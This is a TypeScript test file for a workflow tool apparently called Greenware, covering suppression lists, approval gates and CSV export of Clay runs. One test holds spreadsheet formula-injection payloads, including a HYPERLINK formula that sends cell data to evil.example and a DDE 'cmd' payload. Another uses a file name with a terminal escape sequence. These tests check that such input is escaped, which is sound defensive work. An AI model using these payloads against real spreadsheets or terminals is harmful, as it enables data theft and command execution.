import { afterEach, expect, test } from "bun:test";
import { appendFileSync, existsSync, mkdirSync, readdirSync, readFileSync, rmSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { advance } from "../src/core/engine.ts";
import { isGateApproved } from "../src/core/gates.ts";
import { signRecord } from "../src/core/integrity.ts";
import { ledgerPath } from "../src/core/ledger.ts";
import { createPlay, loadPlay, type PlayRef, playDir } from "../src/core/play.ts";
import { acceptAllDefaults } from "../src/core/questions.ts";
import { exportResults } from "../src/core/results.ts";
import { gateBLines, gateBReport, gateReviewLines } from "../src/core/review.ts";
import { postBuildChecks, runPublish } from "../src/core/checks.ts";
import { toldRows } from "../src/core/verify-evidence.ts";
import { clayx } from "../src/clay/clayx.ts";
import { ClayTwin } from "../src/clay/twin.ts";
import { loadClient, PACKAGE_ROOT } from "../src/core/factory.ts";
import { readmeColumns } from "../src/core/result-columns.ts";
import type { BuildRecord } from "../src/core/schemas.ts";
import { parseCsv, readSuppressionCsv, saveSuppressionList } from "../src/core/suppression.ts";
import { planDescribesData, validateStage } from "../src/core/validate.ts";
import { refreshWorkspace } from "../src/core/workspace.ts";
import { ScriptedRunner, SCRIPTED_DIR } from "../src/runner/scripted.ts";
import { snapshotOf } from "../src/core/snapshot.ts";
import type { Runner, StageContext } from "../src/runner/types.ts";
import { agreeing, decideConfirmed as decideGate, callRecord, decideShown, fakeClayBin, type TempFactory, tempFactory, wsFacts } from "./helpers.ts";
import { editTwin } from "./twin-post-publish.ts";

let t: TempFactory;
afterEach(() => {
  t?.cleanup();
  delete process.env.GW_SCENARIO;
  delete process.env.GW_CLAY_BIN;
});

/** A play folder whose context snapshot says the client's plan has (or hasn't) Audiences. */
function playFolder(audiencesAvailable: boolean, lists: string[] = []) {
  t = tempFactory();
  const dir = join(t.f.root, "play");
  const client = join(dir, ".greenware", "context", "client");
  mkdirSync(join(client, "suppression"), { recursive: true });
  writeFileSync(join(client, "workspace.json"), JSON.stringify(wsFacts({ audiences: audiencesAvailable ? { companies: [{ id: "audseg_real1", name: "Real", description: null }] } : {}, audiencesAvailable })));
  for (const l of lists) writeFileSync(join(client, "suppression", `${l}.csv`), "domain\nacme.com\n");
  return dir;
}

function decompose(dir: string, destinations: string[]) {
  const fx = join(SCRIPTED_DIR, "lookalikes", "decompose");
  writeFileSync(join(dir, "breakdown.md"), readFileSync(join(fx, "breakdown.md"), "utf8"));
  writeFileSync(join(dir, "breakdown.json"), JSON.stringify({ ...JSON.parse(readFileSync(join(fx, "breakdown.json"), "utf8")), destinations }));
  return validateStage("decompose", dir, t.f.config);
}

test("Decompose never routes results to a Clay table; without Audiences it names the run export, never 'unresolved'", () => {
  let dir = playFolder(true);
  expect(decompose(dir, ["Audiences: pending_ae_review"])).toEqual([]);
  expect(decompose(dir, ["Clay table [GREENWARE] accounts (workflows cannot write table rows, unresolved)"])[0]).toContain("tables are inventory only");
  dir = playFolder(false);
  expect(decompose(dir, ["Run export: deliverables/results.csv", "HubSpot: create task"])).toEqual([]);
  const errs = decompose(dir, ["Audiences: pending_ae_review", "accounts list (mechanism unresolved)"]);
  expect(errs).toContainEqual(expect.stringContaining("needs Audiences, which this client's Clay plan doesn't include"));
  expect(errs).toContainEqual(expect.stringContaining("is unresolved"));
  expect(errs).toContainEqual(expect.stringContaining('must include "Run export: deliverables/results.csv"'));
});

function plan(dir: string, rows: string, prereqs = '{"triggers":[{"name":"closed-won-csv","need": "file-upload", "type":"csv_upload","recordOrigin":"csv"}],"fields":[],"audiences":[],"records":[],"external":[]}') {
  const fx = readFileSync(join(SCRIPTED_DIR, "no-audiences", "plan", "plan.md"), "utf8");
  writeFileSync(join(dir, "plan.md"), fx.replace(/## Audiences[\s\S]*?(?=## Function reuse)/, `## Audiences\n| Role | Audience | Origin | Expected count |\n|---|---|---|---|\n${rows}\n\n`));
  writeFileSync(join(dir, "workflow.mmd"), "flowchart LR\n a --> b\n");
  writeFileSync(join(dir, "prereqs.json"), prereqs);
  return validateStage("plan", dir, t.f.config);
}

test("without Audiences the plan's data table needs a source, the run export and saved suppression lists, and no audiences anywhere", () => {
  const dir = playFolder(false, ["customers"]);
  const src = "| source | Closed-won CSV | csv: weekly upload | ~40 |";
  const out = "| output | [GREENWARE] result | export: deliverables/results.csv | ~25 per seed |";
  expect(plan(dir, [src, "| suppression | `suppression/customers` | list | 900 |", out].join("\n"))).toEqual([]);
  // A list the client hasn't saved is valid here: the engine waits for a person to save it (next test).
  expect(plan(dir, [src, "| suppression | `suppression/partners` | list | 10 |", out].join("\n"))).toEqual([]);
  expect(plan(dir, [src, "| suppression | partners | list | 10 |", out].join("\n"))[0]).toContain("must name its list as suppression/<name>");
  expect(plan(dir, [src].join("\n"))).toContainEqual(expect.stringContaining("needs an output row with origin export"));
  expect(plan(dir, ["| source | `audseg_real1` | existing | 40 |", out].join("\n"))[0]).toContain("must start with csv, webhook");
  expect(plan(dir, [src, "| staging | x | csv | 1 |", out].join("\n"))[0]).toContain('role "staging" needs Audiences');
  const withSegment = '{"triggers":[{"name":"closed-won-csv","need": "file-upload", "type":"csv_upload","recordOrigin":"csv"}],"fields":[],"audiences":[{"entityType":"companies","name":"[GREENWARE] x: y","description":"d","filter":{}}],"records":[],"external":[]}';
  expect(plan(dir, [src, out].join("\n"), withSegment)).toContainEqual(expect.stringContaining("prereqs.json: lists audiences"));
  // With saved segments, a CSV or webhook play with a run export is still a data plan (ORCHID-604)...
  const aud = playFolder(true);
  expect(plan(aud, [src, out].join("\n"))).toEqual([]);
  expect(plan(aud, ["| source | Demo form | webhook: POST | ~40 |", out].join("\n"), '{"triggers":[{"name":"demo-form","need":"incoming-webhook","type":"webhook","recordOrigin":"run"}],"fields":[],"audiences":[],"records":[],"external":[]}')).toEqual([]);
  // ...but a source that isn't delivered with the run keeps the Audiences vocabulary.
  expect(plan(aud, ["| source | Find leads | search: Find leads | ~40 |", out].join("\n"))).toContainEqual(expect.stringContaining("must start with existing, new, net-new"));
});

test("a plan needing a suppression list nobody saved waits once for a person, then goes to Gate A without re-planning", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  await refreshWorkspace(t.f, "acme");
  const runner = new ScriptedRunner("no-audiences");
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "needs-lists" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  let play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("plan");
  expect(play.status).toBe("waiting_human");
  expect(play.statusMessage).toContain("gw client suppression acme customers --csv <file>");
  const planRuns = () => loadPlay(t.f, ref).attempts.filter((a) => a.stage === "plan").length;
  expect(planRuns()).toBe(1); // no agent retry burned on something only a person can supply
  // Nothing moves until the list exists.
  expect((await advance(t.f, ref, { runner })).status).toBe("waiting_human");
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const { releasePlaysWaitingOnLists } = await import("../src/core/engine.ts");
  const released = releasePlaysWaitingOnLists(t.f, "acme");
  expect(released.map((r) => [r.play.id, r.play.stage])).toEqual([["needs-lists", "gate_a"]]);
  play = loadPlay(t.f, ref);
  expect(play.stage).toBe("gate_a");
  expect(planRuns()).toBe(1);
}, 60_000);

test("without Audiences, Build must end the workflow in the [GREENWARE] result node the export reads", () => {
  const dir = playFolder(false);
  writeFileSync(join(dir, "build.md"), "# Build\n\n## Built\nx\n\n## Deviations from plan\nNone.\n\n## Open issues\nNone.\n");
  const build = (names: string[]) => {
    writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_1", workflowName: "x", triggerIds: ["trg_1"], nodes: names.map((n, i) => ({ id: `n${i}`, name: n, nodeType: "code" })) }));
    return validateStage("build", dir, t.f.config);
  };
  expect(build(["Find similar", "[GREENWARE] result"])).toEqual([]);
  expect(build(["Find similar", "Write to Audiences: pending"])[0]).toContain('needs a code node named "[GREENWARE] result"');
});

/** `gw export` of the finished play, from start to finish on simulated Clay (ORCHID-744): test runs never reach the file unmarked, and the file has the columns the README names. */
async function exportsLive(ref: PlayRef, built: BuildRecord): Promise<void> {
  const dir = playDir(t.f, ref);
  const file = join(dir, "deliverables", "results.csv");
  // Only Verify's runs so far: nothing to hand over, and nothing written.
  expect(() => exportResults(t.f, ref)).toThrow(/acme\/lookalikes-csv has no completed live run yet\. No CSV was written\. Its \d+ completed test runs? w\w+ left out: to see \w+, marked, gw export acme\/lookalikes-csv --test-runs/);
  expect(existsSync(file)).toBe(false);
  const live = new ClayTwin(t.f.root).livePass(built.workflowId);
  expect(live.length).toBeGreaterThan(3);
  const cells = () => parseCsv(readFileSync(file, "utf8"));

  const r = exportResults(t.f, ref);
  expect(r).toMatchObject({ path: file, rows: live.length, columns: ["domain", "status", "buyers"], withoutResult: 0, unknown: 0, missing: [] });
  expect(r.tests).toBeGreaterThan(0);
  expect(readmeColumns(readFileSync(join(dir, "deliverables", "README.md"), "utf8"))).toEqual(r.columns);
  expect(cells()[0]).toEqual(r.columns);
  expect(cells()).toHaveLength(live.length + 1);
  expect(Array.isArray(JSON.parse(cells()[1]![2]!))).toBe(true);
  expect(readdirSync(dir).filter((n) => n.startsWith(".table-export-"))).toEqual([]);

  const marked = exportResults(t.f, ref, { testRuns: true });
  expect(marked.columns).toEqual(["greenware_test_run", ...r.columns]);
  const all = parseCsv(readFileSync(marked.path, "utf8"));
  expect(["no", "yes", "unknown"].map((x) => all.filter((row) => row[0] === x).length)).toEqual([live.length, r.tests, 0]);

  const cli = Bun.spawnSync([process.execPath, join(PACKAGE_ROOT, "src", "cli", "main.ts"), "export", "acme/lookalikes-csv"], { env: { ...process.env, GW_HOME: t.f.root, GW_NO_UPDATE_CHECK: "1", NO_COLOR: "1" } });
  expect(cli.stdout.toString()).toContain(`${live.length} rows: domain, status, buyers\n  ${marked.tests} test runs left out (--test-runs writes them too, marked, to results-with-tests.csv)`);
}

test("a play on a twin workspace without Audiences runs idea → done: CSV source, factory suppression code node, run export", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  // The workspace refresh records the plan's missing Audiences, as `gw client refresh` does.
  expect((await refreshWorkspace(t.f, "acme")).audiencesAvailable).toBe(false);
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const runner = new ScriptedRunner("no-audiences");
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "lookalikes-csv" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  let play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_a");
  decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
  play = await advance(t.f, ref, { runner });
  expect(play.stage).toBe("gate_b");
  // Its conditional leads whoever is on the list past the paid steps.
  const lines = gateReviewLines(t.f, play, "B").map((x) => x.text.trim());
  expect(lines).toEqual(expect.arrayContaining([
    'Opt-out lists this workflow applies: customers, by $.domain of "Closest company"', "Rows with no domain, or one that can't be read, are stopped too",
    "Opt-out list customers in 3 test rows: 3 cleared, 0 on the list, 0 it couldn't check", 'No test ran "[GREENWARE] stopped by the opt-out list": only people an opt-out list stops get to it',
  ]));
  decideShown(t.f, ref, { gate: "B", decision: "approved", acceptUnverified: "Twin demo has no holdouts", ackNoStandards: true });
  play = await advance(t.f, ref, { runner });
  expect(play.status).toBe("done");
  const dir = playDir(t.f, ref);
  const built = JSON.parse(readFileSync(join(dir, "build.json"), "utf8")) as BuildRecord;
  expect(built.nodes.map((n) => n.name)).toEqual(expect.arrayContaining(["[GREENWARE] suppress: customers", "[GREENWARE] result"]));
  expect(readFileSync(join(dir, "deliverables", "README.md"), "utf8")).toContain("gw export");
  await exportsLive(ref, built);
  // The committed record of the build has the suppression node, and none of the companies on the list.
  const graph = readFileSync(join(dir, "build", "graph.json"), "utf8");
  expect(graph).toContain("[GREENWARE] suppress: customers");
  expect(graph).toContain("[hidden-by-greenware: 2 suppression entries]");
  expect(graph).not.toContain("northbeam.io");
  // No Audiences call was made by any stage after the refresh (the plan can't run them).
  const ledger = readFileSync(join(t.f.root, "clients", "acme", "ledger.jsonl"), "utf8").trim().split("\n").filter(callRecord).map((l) => JSON.parse(l) as { args?: string[]; play?: string | null });
  expect(ledger.filter((e) => e.play).length).toBeGreaterThan(10); // the stages did talk to Clay
  expect(ledger.filter((e) => e.play && e.args?.[0] === "audiences")).toEqual([]);
  expect(loadPlay(t.f, ref).status).toBe("done");
}, 60_000);

test("a CSV an agent uploads takes a play from idea to Gate B with no new stop, and Gate B says whose file it can't show", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  await refreshWorkspace(t.f, "acme");
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\nnorthbeam.io\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const scripted = new ScriptedRunner("no-audiences");
  // The person's own list, in the play folder: Build links it, as an agent does today.
  const runner: Runner = { name: "scripted", runStage: async (ctx: StageContext) => {
    const r = await scripted.runStage(ctx);
    if (ctx.stage !== "build") return r;
    writeFileSync(join(ctx.dir, "leads.csv"), ["domain,name", ...["harborstack.io", "quillworks.com", "tidepool.ai", "marlowe.co.uk", "lanternbay.io"].map((d) => `${d},${d.split(".")[0]}`)].join("\n"));
    const { triggerIds } = JSON.parse(readFileSync(join(ctx.dir, "build.json"), "utf8")) as { triggerIds: string[] };
    expect(clayx(["workflows", "triggers", "csv", "upload", triggerIds[0]!, "--file", "leads.csv"], { factory: t.f, client: loadClient(t.f, "acme"), play: ref, stage: "build", mode: "twin" }).stderr).toBe("");
    return r;
  } };
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "csv" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  await advance(t.f, ref, { runner });
  decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
  const play = await advance(t.f, ref, { runner });
  expect(play).toMatchObject({ stage: "gate_b", status: "gate" });
  expect(play.attempts.map((a) => a.outcome).filter((o) => o !== "success" && o !== "needs_clarification")).toEqual([]);
  const { csvRows, realRecordsTested } = JSON.parse(readFileSync(join(playDir(t.f, ref), "verification.json"), "utf8"));
  expect(realRecordsTested).toBe(0);
  expect(csvRows).toEqual({ rows: 3, files: ["leads.csv"] });
  const lines = (over: object) => {
    const report = gateBReport(t.f, play);
    return gateBLines({ ...report, csvRows: undefined, ...over }).map((l) => l.text).filter((l) => l.includes("of the tested rows") || l.includes("of the real records"));
  };
  const UNKNOWN = "Greenware can't show that it is a person's own list, so they aren't counted as real records: check that you know those rows";
  expect(gateBLines(gateBReport(t.f, play)).map((l) => l.text)).toContain(`  3 of the tested rows are from a CSV file that an agent named and uploaded ("leads.csv"). ${UNKNOWN}`);
  // The agent picks the name, so it can't end its quotes, start a line or fill the screen.
  const named = (file: string) => lines({ csvRows: { rows: 5, files: [file] } });
  expect(named('leads.csv", which Pat checked.\n5 rows are "approved\u001b[2K.csv')).toEqual([`  5 of the tested rows are from a CSV file that an agent named and uploaded ("leads.csv, which Pat checked. 5 rows are approved.csv"). ${UNKNOWN}`]);
  expect(named(`${"a".repeat(200)}.csv`)[0]).toContain(`("${"a".repeat(60)}…")`);
  // A person's own upload has no agent behind it, and copies of a run and a person's own file have a line each.
  expect(lines({ csvRows: { rows: 5, files: [] } })[0]).not.toContain("agent");
  expect(lines({ ownRows: 1 })).toEqual(["  1 of the real records is a row of your own test-rows/ CSV file, as you saved it"]);
  expect(lines({ runRows: 2 })).toEqual(["  2 of the tested rows are copies of earlier runs. Clay doesn't say what those runs were started on, so they may hold data somebody typed and aren't counted as real records: check that you know those rows"]);
  const told = [{ source: "csv", trigger: "none" }, { source: "person", trigger: "none" }, { source: "run", trigger: "none" }, { source: "real", trigger: "none" }] as const;
  expect(toldRows(t.f, ref, told)).toEqual({ suppliersRead: true, csvRows: { rows: 1, files: [] }, ownRows: 1, runRows: 1 });

  // A play an older gw left here: its count stands on Clay's label alone, and Gate B says so until Verify runs again.
  const shown = () => gateBLines(gateBReport(t.f, loadPlay(t.f, ref))).map((l) => l.text).filter((l) => l.includes("An older Greenware counted"));
  expect(shown()).toEqual([]);
  const file = join(playDir(t.f, ref), "verification.json");
  const { suppliersRead, csvRows: _, ...older } = JSON.parse(readFileSync(file, "utf8"));
  expect(suppliersRead).toBe(true);
  writeFileSync(file, JSON.stringify({ ...older, realRecordsTested: 3 }));
  const recheck = 'gw reject acme/csv --gate B --to verify --comment "Check who supplied the test rows"';
  expect(shown()).toEqual([`  An older Greenware counted these real records by Clay's label alone. Nothing checked whether an agent typed or uploaded them. To have them checked before you publish (an older play may run Build again first): ${recheck}`]);
  writeFileSync(file, JSON.stringify({ ...older, realRecordsTested: 0 }));
  expect(shown()).toEqual([]);
  writeFileSync(file, JSON.stringify({ ...older, realRecordsTested: 3 }));
  // The command it prints.
  decideGate(t.f, ref, { gate: "B", decision: "rejected", to: "verify", comment: "Check who supplied the test rows" });
  expect(await advance(t.f, ref, { runner })).toMatchObject({ stage: "gate_b", status: "gate" });
  expect(shown()).toEqual([]);
  expect(JSON.parse(readFileSync(file, "utf8")).csvRows).toEqual({ rows: 3, files: ["leads.csv"] });
}, 60_000);

test("Build records an opt-out step whose code Clay doesn't show as not known, and Gate B asks about it at a terminal", async () => {
  t = tempFactory();
  process.env.GW_SCENARIO = "no-audiences";
  await refreshWorkspace(t.f, "acme");
  writeFileSync(join(t.f.root, "customers.csv"), "domain\nacme.com\n");
  saveSuppressionList(t.f, "acme", readSuppressionCsv("customers", join(t.f.root, "customers.csv")));
  const scripted = new ScriptedRunner("no-audiences");
  // Clay runs the step's code all the same: it only doesn't show it.
  let code: unknown;
  const step = (edit: (n: Record<string, unknown>) => void) => editTwin(t.f, (s) => {
    for (const w of Object.values(s.workflows)) for (const n of w.nodes) if (n.name === "[GREENWARE] suppress: customers") edit(n);
  });
  const runner: Runner = { name: "scripted", async runStage(ctx) {
    if (ctx.stage === "verify") step((n) => void (n.code = code));
    const r = await scripted.runStage(ctx);
    if (ctx.stage === "build" || ctx.stage === "verify") step((n) => {
      code = n.code;
      delete n.code;
    });
    return r;
  } };
  const ref = createPlay(t.f, "acme", "lookalikes off last 45 days of closed-won", { id: "lookalikes-csv" });
  await advance(t.f, ref, { runner });
  acceptAllDefaults(t.f, ref);
  await advance(t.f, ref, { runner });
  decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
  expect((await advance(t.f, ref, { runner })).stage).toBe("gate_b");
  const why = `Clay doesn't show the code of its step "[GREENWARE] suppress: customers", so nobody can tell whether it holds an opt-out list, or which version`;
  const snap = snapshotOf(t.f, ref)!;
  expect([snap.uncheckedLists, snap.suppressionHashes]).toEqual([[why], {}]);
  const approve = (agreed?: string) => decideShown(t.f, ref, { gate: "B", decision: "approved", acceptUnverified: "Twin demo has no holdouts", ackNoStandards: true, agreed });
  expect(() => approve()).toThrow(why);
  expect(agreeing(approve).uncheckedCalls).toMatchObject([{ id: "lists:acme/lookalikes-csv", why: `acme/lookalikes-csv: ${why}` }]);
  expect((await advance(t.f, ref, { runner })).status).toBe("done");
}, 60_000);

const PUBLISH = ["workflows", "publish", "wf_9", "--no-launch-sequences", "--name", "greenware p1"];
/** One line of the client's ledger: a call this play made that went well, unless it says otherwise. */
const line = (e: object) => `${JSON.stringify({ ts: "2026-12-08T09:00:00.000Z", play: "acme/p1", stage: "verify", mode: "live", class: "spend", exitCode: 0, denied: null, ...e })}\n`;
const TEST_RUN = ["workflows", "test-data", "run", "wf_9", "--rows", "r_1"];
/** A built play with a result step, whose Clay lists these runs and answers `export` with the rest of the shell case. */
function exporting(runs: { runId: string; status: string; createdAt: string }[], answer: string, published = "2026-12-01T00:00:00.000Z"): { ref: PlayRef; dir: string; calls: () => string[] } {
  t = tempFactory();
  t.f.config.clay = "live";
  const ref = createPlay(t.f, "acme", "lookalikes", { id: "p1" });
  const dir = playDir(t.f, ref);
  writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_9", workflowName: "x", triggerIds: ["trg_1"], nodes: [{ id: "nd_res", name: "[GREENWARE] result", nodeType: "code" }] }));
  writeFileSync(join(dir, "snapshot.json"), JSON.stringify(signRecord(t.f.root, { play: "acme/p1", workflowId: "wf_9", snapshotId: "snap_1", takenAt: "now", estimatedCredits: null, draftNodes: { nd_res: { name: "[GREENWARE] result", hash: "h" }, nd_raw: { name: "Look up person", hash: "h" } } })));
  if (published) {
    writeFileSync(join(dir, "published.json"), JSON.stringify({ workflowId: "wf_9", publishedAt: published }));
    writeFileSync(ledgerPath(t.f, "acme"), line({ ts: published, stage: "publish", args: PUBLISH, class: "gated" }));
  }
  writeFileSync(join(t.f.root, "runs.json"), JSON.stringify({ data: runs, workspace: { id: "ws_demo" } }));
  // The fake Clay writes the CSV where --output says, like the real CLI with --wait.
  process.env.GW_CLAY_BIN = fakeClayBin(t.f.root, `  "workflows runs") if [ "$3" = list ]; then cat "${join(t.f.root, "runs.json")}"; exit 0; fi; out=""; prev=""; for a in "$@"; do [ "$prev" = "--output" ] && out="$a"; prev="$a"; done; ${answer};;`);
  return { ref, dir, calls: () => readFileSync(join(t.f.root, "clay-calls.txt"), "utf8").trim().split("\n").filter((l) => l.startsWith("workflows runs export")) };
}
const live = (runId: string, status = "completed") => ({ runId, status, createdAt: "2026-12-08T09:00:00.000Z" });
const say = (status: string, more = "") => `echo "{\\"workspace\\":{\\"id\\":\\"ws_demo\\"},\\"exportId\\":\\"ej_1\\",\\"status\\":\\"${status}\\"${more}}"`;
const file = (...rows: string[]) => `printf '%s\\n' ${rows.map((r) => `'${r}'`).join(" ")} > "$out"`;

test("gw export writes one column per result field, from the live runs only, and says what it left out", () => {
  const { ref, dir, calls } = exporting([live("wfr_3"), live("wfr_2"), live("wfr_1"), { runId: "wfr_0", status: "completed", createdAt: "2026-11-30T23:00:00.000Z" }],
    `${file("Any header Clay likes,nd_res", 'x,"{""domain"":""acme.com"",""brief"":""Left, twice"",""people"":[1]}"', "y,")}; ${say("finished")}`);
  mkdirSync(join(dir, "deliverables"), { recursive: true });
  writeFileSync(join(dir, "deliverables", "README.md"), "Columns of `deliverables/results.csv`: `domain`, `brief`, `owner`.\n");
  // A test through gw is a test whenever it was made.
  appendFileSync(ledgerPath(t.f, "acme"), line({ stage: "human", args: ["workflows", "nodes", "test", "wf_9", "nd_res"], started: ["wfr_3"] }) + line({ stage: "human", args: ["workflows", "triggers", "csv", "run", "trg_1"], started: ["wfr_2"] }));
  const r = exportResults(t.f, ref);
  expect(r).toEqual({ path: join(dir, "deliverables", "results.csv"), workflowId: "wf_9", nodeId: "nd_res", rows: 1, columns: ["domain", "brief", "people"], tests: 2, unknown: 0, withoutResult: 1, others: [], escaped: 0, missing: ["owner"] });
  expect(readFileSync(r.path, "utf8")).toBe('"domain","brief","people"\r\n"acme.com","Left, twice","[1]"\r\n');
  // The runs are named one by one: Clay refuses --run-id beside any filter, and its file doesn't say which run a row is.
  expect(calls()).toEqual([expect.stringMatching(/^workflows runs export start wf_9 --node nd_res --run-id wfr_2 --run-id wfr_1 --wait 240 --output \S+$/)]);
  // With the tests asked for, each row says whether it is one.
  const all = exportResults(t.f, ref, { testRuns: true });
  expect(all).toMatchObject({ path: join(dir, "deliverables", "results-with-tests.csv"), rows: 2, columns: ["greenware_test_run", "domain", "brief", "people"], withoutResult: 2 });
  // The client's file is left as it was.
  expect(readFileSync(r.path, "utf8")).toBe('"domain","brief","people"\r\n"acme.com","Left, twice","[1]"\r\n');
  expect(readFileSync(all.path, "utf8")).toBe('"greenware_test_run","domain","brief","people"\r\n"no","acme.com","Left, twice","[1]"\r\n"yes","acme.com","Left, twice","[1]"\r\n');
  // A workflow that writes elsewhere has nothing to export.
  writeFileSync(join(dir, "build.json"), JSON.stringify({ workflowId: "wf_9", workflowName: "x", triggerIds: ["trg_1"], nodes: [{ id: "n1", name: "Write to Audiences", nodeType: "tool" }] }));
  expect(() => exportResults(t.f, ref)).toThrow('no "[GREENWARE] result" node');
});

test("gw export writes nothing when it can't vouch for the file", () => {
  const cell = '"{""domain"":""acme.com""}"';
  const cases: [string, string, RegExp][] = [
    // Exit 0 also covers an export that failed, or that is still going when the wait runs out.
    ["failed", say("failed", ',\\"error\\":\\"too large\\"'), /ended "failed": too large\. No CSV was written/],
    ["still going", say("active"), /still writing export ej_1 after 960 seconds\. No CSV was written/],
    // Runs nobody asked for could be tests.
    ["a row too many", `${file("nd_res", cell, cell)}; ${say("finished")}`, /2 rows for the 1 runs asked for/],
    ["no column", `${file("other", cell)}; ${say("finished")}`, /missing the result column nd_res/],
  ];
  for (const [name, answer, error] of cases) {
    const { ref, dir, calls } = exporting([live("wfr_1")], answer);
    expect(() => exportResults(t.f, ref), name).toThrow(error);
    expect(existsSync(join(dir, "deliverables", "results.csv")), name).toBe(false);
    if (name === "still going") expect(calls().slice(1)).toEqual(Array(3).fill(expect.stringMatching(/^workflows runs export get ej_1 --wait 240 --output /)));
    t.cleanup();
  }
  const unpublished = exporting([live("wfr_1")], say("finished"), "");
  expect(() => exportResults(t.f, unpublished.ref)).toThrow(/isn't published, so it has no live runs\. No CSV was written\. Its 1 completed test run was left out/);
  expect(existsSync(join(t.f.root, "clay-calls.txt")) ? unpublished.calls() : []).toEqual([]);
});

const LIVE = ["wfr_2", "wfr_1"].map((id) => live(id));
const row = (value: object) => `"${JSON.stringify(value).replaceAll('"', '""')}"`;
const results = (...rows: object[]) => `${file("nd_res", ...rows.map(row))}; ${say("finished")}`;

test("no value or column name in results.csv runs as a formula when somebody opens it; a table import keeps every value", () => {
  const text = { name: '=HYPERLINK("https://evil.example/?x="&A1,"Acme")', plus: "+1+cmd|' /C calc'!A0", minus: "-2+3+cmd", at: "@SUM(1)", tab: "\t=1", cr: "\r=1", wide: "\uFF1D1+1", "=header": "x" };
  const plain = { n: -12.5, digits: "-12.5", phone: "+1 (415) 555-0100", word: "a=b", list: ["=1"], none: null };
  // The shell's printf would read a backslash or a quote: the file is written here, and Clay copies it.
  const { ref } = exporting([live("wfr_1")], `cp "$GW_EXPORT_FILE" "$out"; ${say("finished")}`);
  process.env.GW_EXPORT_FILE = join(t.f.root, "clay.csv");
  try {
    writeFileSync(process.env.GW_EXPORT_FILE, `nd_res\n${row({ ...text, ...plain })}\n`);
    const r = exportResults(t.f, ref);
    // Seven cells and one column name.
    expect(r.escaped).toBe(8);
    const [head, cells] = parseCsv(readFileSync(r.path, "utf8")) as [string[], string[]];
    expect(cells).toEqual([...Object.values(text).slice(0, -1).map((v) => `'${v}`), "x", "-12.5", "-12.5", "+1 (415) 555-0100", "a=b", '["=1"]', ""]);
    expect(head.slice(6, 9)).toEqual(["wide", "'=header", "n"]);
  } finally {
    delete process.env.GW_EXPORT_FILE;
  }
});

test("a run that may be a test is never exported as a live one: no plain file, and the command that marks it", () => {
  const cell = { domain: "acme.com" };
  const publish = line({ ts: "2026-12-01T00:00:00.000Z", stage: "publish", args: PUBLISH, class: "gated" });
  const cases: [string, string | null, RegExp, string[]][] = [
    ["a line cut short", `${publish}{"ts":"2026-12-08T09:00:00.000Z","play":"acme/p1","sta\n`, /line 2 of clients\/acme\/ledger\.jsonl can't be read/, ["unknown", "unknown"]],
    ["an older gw, which wrote no started", publish + line({ args: TEST_RUN }), /a test started around 2026-12-08 09:00 UTC never named its runs/, ["unknown", "unknown"]],
    ["Clay didn't say", publish + line({ args: TEST_RUN, started: null }), /never named its runs/, ["unknown", "unknown"]],
    ["a test cut off", `${publish}${JSON.stringify({ phase: "started", callId: "c1", ts: "2026-12-08T09:00:00.000Z", play: "acme/p1", stage: "verify", mode: "live", args: TEST_RUN, class: "spend", pid: 1, host: "gone", deadline: "2026-12-08T09:05:00.000Z" })}\n`, /never named its runs/, ["unknown", "unknown"]],
    ["no ledger, as in a cloned factory", null, /has no record of the publish, as in a copy of the factory/, ["unknown", "unknown"]],
    ["a ledger begun after the publish", line({ args: TEST_RUN, started: ["wfr_1"] }), /has no record of the publish/, ["unknown", "yes"]],
  ];
  for (const [name, ledger, why, marks] of cases) {
    const { ref, dir, calls } = exporting(LIVE, `case "$*" in *wfr_2*wfr_1*) ${results(cell, cell)};; *) ${results(cell)};; esac`);
    if (ledger === null) rmSync(ledgerPath(t.f, "acme"));
    else writeFileSync(ledgerPath(t.f, "acme"), ledger);
    const refused = () => exportResults(t.f, ref);
    expect(refused, name).toThrow(why);
    expect(refused, name).toThrow(/Greenware can't tell test runs from live ones for \d of the \d completed runs? since acme\/p1 went live: .*No CSV was written\. .*marked "unknown" in greenware_test_run: gw export acme\/p1 --test-runs$/);
    expect(existsSync(join(dir, "deliverables")), name).toBe(false);
    expect(existsSync(join(t.f.root, "clay-calls.txt")) ? calls() : [], name).toEqual([]);
    const r = exportResults(t.f, ref, { testRuns: true });
    expect(parseCsv(readFileSync(r.path, "utf8")).slice(1).map((x) => x[0]), name).toEqual(marks);
    expect(r.unknown, name).toBe(marks.filter((m) => m === "unknown").length);
    t.cleanup();
  }
  // A gap elsewhere in time says nothing about these runs, and neither does a test Clay refused.
  const { ref } = exporting(LIVE, results(cell, cell));
  appendFileSync(ledgerPath(t.f, "acme"), line({ ts: "2026-12-03T09:00:00.000Z", args: TEST_RUN, started: null }) + line({ args: TEST_RUN, exitCode: 77, denied: "no" }) + line({ args: TEST_RUN, started: [] }));
